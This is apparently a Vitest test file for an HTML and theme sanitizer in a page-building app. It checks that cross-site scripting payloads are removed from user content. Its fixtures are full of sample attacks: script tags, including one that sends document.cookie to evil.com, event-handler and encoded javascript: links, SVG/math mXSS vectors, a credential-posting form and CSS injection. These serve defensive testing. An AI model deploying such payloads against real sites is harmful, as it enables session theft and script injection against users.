import { describe, expect, it } from "vitest";
import {
  cleanClassList,
  cleanPageInfo,
  cleanSectionHtml,
  cleanTheme,
  isSafeHref,
  isSafeImageUrl,
} from "../sanitize";
import { DEFAULT_THEME } from "../types";

describe("cleanSectionHtml — script removal", () => {
  it("strips inline and external <script> tags including their content", () => {
    const dirty = `
      <div class="p-6">
        <h1>Hello</h1>
        <script>alert("xss")</script>
        <script src="https://evil.com/pwn.js"></script>
        <ScRiPt type="text/javascript">fetch("https://evil.com?c="+document.cookie)</ScRiPt>
        <p>Safe copy</p>
      </div>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toContain("alert(");
    expect(clean).not.toContain("evil.com");
    expect(clean).not.toContain("document.cookie");
    expect(clean).toContain("<h1>Hello</h1>");
    expect(clean).toContain("<p>Safe copy</p>");
  });

  it("neutralizes nested/split script tags like <scr<script>ipt>", () => {
    const dirty = `<p>Hi</p><scr<script>ipt>alert(1)</scr</script>ipt>`;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toMatch(/<script/i);
    expect(clean).toContain("<p>Hi</p>");
  });

  it("strips <noscript>, <template>, <object>, <embed>, <applet>, <style>, <base>, <meta>, <link>", () => {
    const dirty = `
      <base href="https://evil.com/">
      <meta http-equiv="refresh" content="0;url=https://evil.com">
      <link rel="stylesheet" href="https://evil.com/steal.css">
      <style>body { background: url(https://evil.com/pixel.png); }</style>
      <noscript><img src="https://evil.com/track.png"></noscript>
      <template><script>alert(1)</script></template>
      <object data="https://evil.com/x.swf"></object>
      <embed src="https://evil.com/x.swf">
      <applet code="Evil.class"></applet>
      <p class="text-fg">Visible text</p>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toMatch(
      /<(base|meta|link|style|noscript|template|object|embed|applet|script)\b/i,
    );
    expect(clean).not.toContain("evil.com");
    expect(clean).toContain('<p class="text-fg">Visible text</p>');
  });
});

describe("cleanSectionHtml — event handlers", () => {
  it("strips all on* event handler attributes regardless of tag or casing", () => {
    const dirty = `
      <div onclick="alert(1)" onmouseover="steal()" onpointerenter="x()" class="p-4">
        <a href="https://github.com/maya" OnClick="alert(2)" onfocus="alert(3)">GitHub</a>
        <img src="https://abc123.public.blob.vercel-storage.com/avatar.webp" alt="Maya" onerror="alert(4)" onload="alert(5)">
        <details open ontoggle="alert(6)"><summary onanimationstart="alert(7)">Info</summary></details>
      </div>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toMatch(/\bon[a-z]+\s*=/i);
    expect(clean).not.toContain("alert(");
    expect(clean).not.toContain("steal(");
    expect(clean).toContain('href="https://github.com/maya"');
    expect(clean).toContain(
      'src="https://abc123.public.blob.vercel-storage.com/avatar.webp"',
    );
  });
});

describe("cleanSectionHtml — iframes, forms, and SVGs", () => {
  it("removes iframes, frames, and portals completely", () => {
    const dirty = `
      <div class="space-y-4">
        <iframe src="https://evil.com/phish">fallback</iframe>
        <iframe srcdoc="<script>alert(1)</script>"></iframe>
        <frame src="https://evil.com"></frame>
        <portal src="https://evil.com"></portal>
        <p>Still here</p>
      </div>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toMatch(/<(iframe|frame|frameset|portal|script)\b/i);
    expect(clean).not.toContain("evil.com");
    expect(clean).not.toContain("fallback");
    expect(clean).toContain("<p>Still here</p>");
  });

  it("removes forms and form controls", () => {
    const dirty = `
      <section>
        <h2>Contact</h2>
        <form action="https://evil.com/steal" method="post">
          <fieldset>
            <input type="email" name="email" value="victim@example.com">
            <textarea>secret</textarea>
            <select><option>one</option></select>
            <button type="submit">Send</button>
          </fieldset>
        </form>
        <a href="mailto:maya@okafor.dev">Email me</a>
      </section>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toMatch(
      /<(form|input|textarea|select|option|button|fieldset)\b/i,
    );
    expect(clean).not.toContain("evil.com");
    expect(clean).toContain('href="mailto:maya@okafor.dev"');
  });

  it("strips inline <svg> and <math> mXSS vectors", () => {
    const dirty = `
      <svg onload="alert(1)"><script>alert(2)</script><path d="M0 0h10"/></svg>
      <svg><foreignObject><iframe src="https://evil.com"></iframe></foreignObject></svg>
      <math><mtext><script>alert(3)</script></mtext></math>
      <p>Clean</p>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toMatch(/<(svg|math|foreignObject|script|iframe)\b/i);
    expect(clean).not.toContain("alert(");
    expect(clean).toContain("<p>Clean</p>");
  });
});

describe("cleanSectionHtml — JavaScript & dangerous links", () => {
  const maliciousLinks = [
    `<a href="javascript:alert(1)">click</a>`,
    `<a href="JaVaScRiPt:alert(1)">click</a>`,
    `<a href="   javascript:alert(1)">click</a>`,
    `<a href="java&#x09;script:alert(1)">click</a>`,
    `<a href="java&#10;script:alert(1)">click</a>`,
    `<a href="&#106;avascript:alert(1)">click</a>`,
    `<a href="&#x6A;avascript:alert(1)">click</a>`,
    `<a href="vbscript:msgbox(1)">click</a>`,
    `<a href="data:text/html,<script>alert(1)</script>">click</a>`,
    `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>`,
    `<a href="//evil.com/phish">click</a>`,
  ];

  it.each(maliciousLinks)("strips unsafe href from %s", (payload) => {
    const clean = cleanSectionHtml(payload);

    expect(clean).not.toMatch(/href\s*=/i);
    expect(clean).not.toMatch(/javascript:/i);
    expect(clean).not.toMatch(/vbscript:/i);
    expect(clean).not.toMatch(/data:/i);
    expect(clean).not.toMatch(/<script/i);
  });

  it("keeps normal external, mailto, tel, and anchor links and enforces rel on external links", () => {
    const html = `
      <nav>
        <a href="https://github.com/mayaokafor" target="_blank">GitHub</a>
        <a href="https://linkedin.com/in/mayaokafor">LinkedIn</a>
        <a href="mailto:maya@okafor.dev">Email</a>
        <a href="tel:+351912345678">Call</a>
        <a href="#work">Selected work</a>
      </nav>
    `;
    const clean = cleanSectionHtml(html);

    expect(clean).toContain('href="https://github.com/mayaokafor"');
    expect(clean).toContain('target="_blank"');
    expect(clean).toContain('rel="noopener noreferrer"');
    expect(clean).toContain('href="https://linkedin.com/in/mayaokafor"');
    expect(clean).toContain('href="mailto:maya@okafor.dev"');
    expect(clean).toContain('href="tel:+351912345678"');
    expect(clean).toContain('href="#work"');
  });

  it("validates href URLs directly via isSafeHref", () => {
    expect(isSafeHref("https://github.com/folio")).toBe(true);
    expect(isSafeHref("http://example.com")).toBe(true);
    expect(isSafeHref("mailto:hello@example.com")).toBe(true);
    expect(isSafeHref("tel:+15551234567")).toBe(true);
    expect(isSafeHref("#projects")).toBe(true);

    expect(isSafeHref("javascript:alert(1)")).toBe(false);
    expect(isSafeHref("  \t\njavascript:alert(1)")).toBe(false);
    expect(isSafeHref("vbscript:msgbox(1)")).toBe(false);
    expect(isSafeHref("data:text/html,hi")).toBe(false);
    expect(isSafeHref("//evil.com/x")).toBe(false);
  });
});

describe("cleanSectionHtml — image storage allowlist & CSS safety", () => {
  it("allows Vercel Blob HTTPS images and removes external/untrusted images", () => {
    const dirty = `
      <div>
        <img src="https://xyz123.public.blob.vercel-storage.com/portfolio/hero.webp" alt="Hero" class="rounded-2xl">
        <img src="https://evil.com/tracker.png" alt="Tracker">
        <img src="http://xyz123.public.blob.vercel-storage.com/insecure.png" alt="Insecure">
        <img src="data:image/svg+xml,<svg onload=alert(1)>" alt="Data SVG">
        <img src="//evil.com/proto-relative.png" alt="Proto">
        <img alt="No src">
      </div>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).toContain(
      'src="https://xyz123.public.blob.vercel-storage.com/portfolio/hero.webp"',
    );
    expect(clean).not.toContain("evil.com");
    expect(clean).not.toContain("insecure.png");
    expect(clean).not.toContain("data:image");
    expect(clean).not.toContain("No src");
    expect(clean.match(/<img\b/g)?.length).toBe(1);
  });

  it("validates image URLs directly via isSafeImageUrl", () => {
    expect(
      isSafeImageUrl("https://store1.public.blob.vercel-storage.com/a/b.png"),
    ).toBe(true);
    expect(isSafeImageUrl("/templates/portfolio/hero-cloister.jpg")).toBe(true);
    expect(isSafeImageUrl("/templates/link-in-bio/avatar-soraia.webp")).toBe(
      true,
    );
    expect(isSafeImageUrl("/templates/../secret.jpg")).toBe(false);
    expect(isSafeImageUrl("/templates/portfolio/icon.svg")).toBe(false);
    expect(isSafeImageUrl("/templates/portfolio/hero.jpg?x=1")).toBe(false);
    expect(isSafeImageUrl("/api/internal/image.png")).toBe(false);
    expect(isSafeImageUrl("https://evil.com/a.png")).toBe(false);
    expect(
      isSafeImageUrl("https://user:pass@store1.public.blob.vercel-storage.com/a.png"),
    ).toBe(false);
    expect(
      isSafeImageUrl(
        "https://saq4jkdhzf4qie1a.public.blob.vercel-storage.com/uploads/u1/profile/avatar.png",
        { blobStoreHost: "saq4jkdhzf4qie1a.public.blob.vercel-storage.com" },
      ),
    ).toBe(true);
    expect(
      isSafeImageUrl(
        "https://otherstore.public.blob.vercel-storage.com/uploads/u1/profile/avatar.png",
        { blobStoreHost: "saq4jkdhzf4qie1a.public.blob.vercel-storage.com" },
      ),
    ).toBe(false);
    expect(
      isSafeImageUrl("https://cdn.folio.site/a.png", {
        blobStoreHost: "saq4jkdhzf4qie1a.public.blob.vercel-storage.com",
      }),
    ).toBe(false);
    expect(
      isSafeImageUrl("https://images.unsplash.com/photo-123.jpg", {
        blobStoreHost: "saq4jkdhzf4qie1a.public.blob.vercel-storage.com",
      }),
    ).toBe(false);
  });

  it("keeps app-hosted /templates images in cleanSectionHtml and strips unsafe relative paths", () => {
    const html = `
      <div>
        <img src="/templates/portfolio/hero-cloister.jpg" alt="Cloister" class="w-full">
        <img src="/templates/../private.jpg" alt="Traversal">
        <img src="/templates/portfolio/vector.svg" alt="SVG">
        <img src="/other/image.jpg" alt="Other">
      </div>
    `;
    const clean = cleanSectionHtml(html);

    expect(clean).toContain('src="/templates/portfolio/hero-cloister.jpg"');
    expect(clean).not.toContain("private.jpg");
    expect(clean).not.toContain("vector.svg");
    expect(clean).not.toContain("/other/image.jpg");
    expect(clean.match(/<img\b/g)?.length).toBe(1);
  });

  it("strips inline style attributes and CSS url() vectors inside Tailwind arbitrary classes", () => {
    const dirty = `
      <div
        style="background-image: url(https://evil.com/track.png); color: red"
        class="p-6 bg-surface md:grid-cols-2 bg-[url(https://evil.com/pixel.png)] [background-image:url('https://evil.com/2.png')] text-[clamp(2rem,4vw,3.5rem)]"
      >
        Content
      </div>
    `;
    const clean = cleanSectionHtml(dirty);

    expect(clean).not.toContain("style=");
    expect(clean).not.toContain("evil.com");
    expect(clean).not.toContain("url(");
    expect(clean).toContain("p-6");
    expect(clean).toContain("bg-surface");
    expect(clean).toContain("md:grid-cols-2");
    expect(clean).toContain("text-[clamp(2rem,4vw,3.5rem)]");
  });

  it("cleans individual class lists while keeping legitimate Tailwind utilities", () => {
    const result = cleanClassList(
      "mx-auto max-w-5xl bg-accent/15 hover:opacity-90 bg-[url(https://evil.com)] [behavior:url(x.htc)]",
    );
    expect(result).toBe("mx-auto max-w-5xl bg-accent/15 hover:opacity-90");
  });
});

describe("cleanTheme & cleanPageInfo", () => {
  it("rejects CSS injection in theme colors and unknown fonts", () => {
    const theme = cleanTheme(
      {
        bg: "#fff",
        accent: "red; } body { background: url(https://evil.com) }",
        displayFont: "EvilFont'; @import url(https://evil.com);" as never,
        bodyFont: "JetBrains Mono",
      },
      DEFAULT_THEME,
    );

    expect(theme.bg).toBe("#FFFFFF");
    expect(theme.accent).toBe(DEFAULT_THEME.accent);
    expect(theme.displayFont).toBe(DEFAULT_THEME.displayFont);
    expect(theme.bodyFont).toBe("JetBrains Mono");
  });

  it("strips HTML/scripts from page info and blocks non-storage OG images", () => {
    const page = cleanPageInfo({
      title: `Maya <script>alert(1)</script> & Co`,
      description: `<b>Fast</b> UI <iframe src="https://evil.com"></iframe>`,
      lang: `en"><script>alert(1)</script>`,
      ogImage: "https://evil.com/og.png",
      showBadge: false,
    });

    expect(page.title).toBe("Maya & Co");
    expect(page.description).toBe("Fast UI");
    expect(page.lang).toBe("en");
    expect(page.ogImage).toBeNull();
    expect(page.showBadge).toBe(false);
  });
});
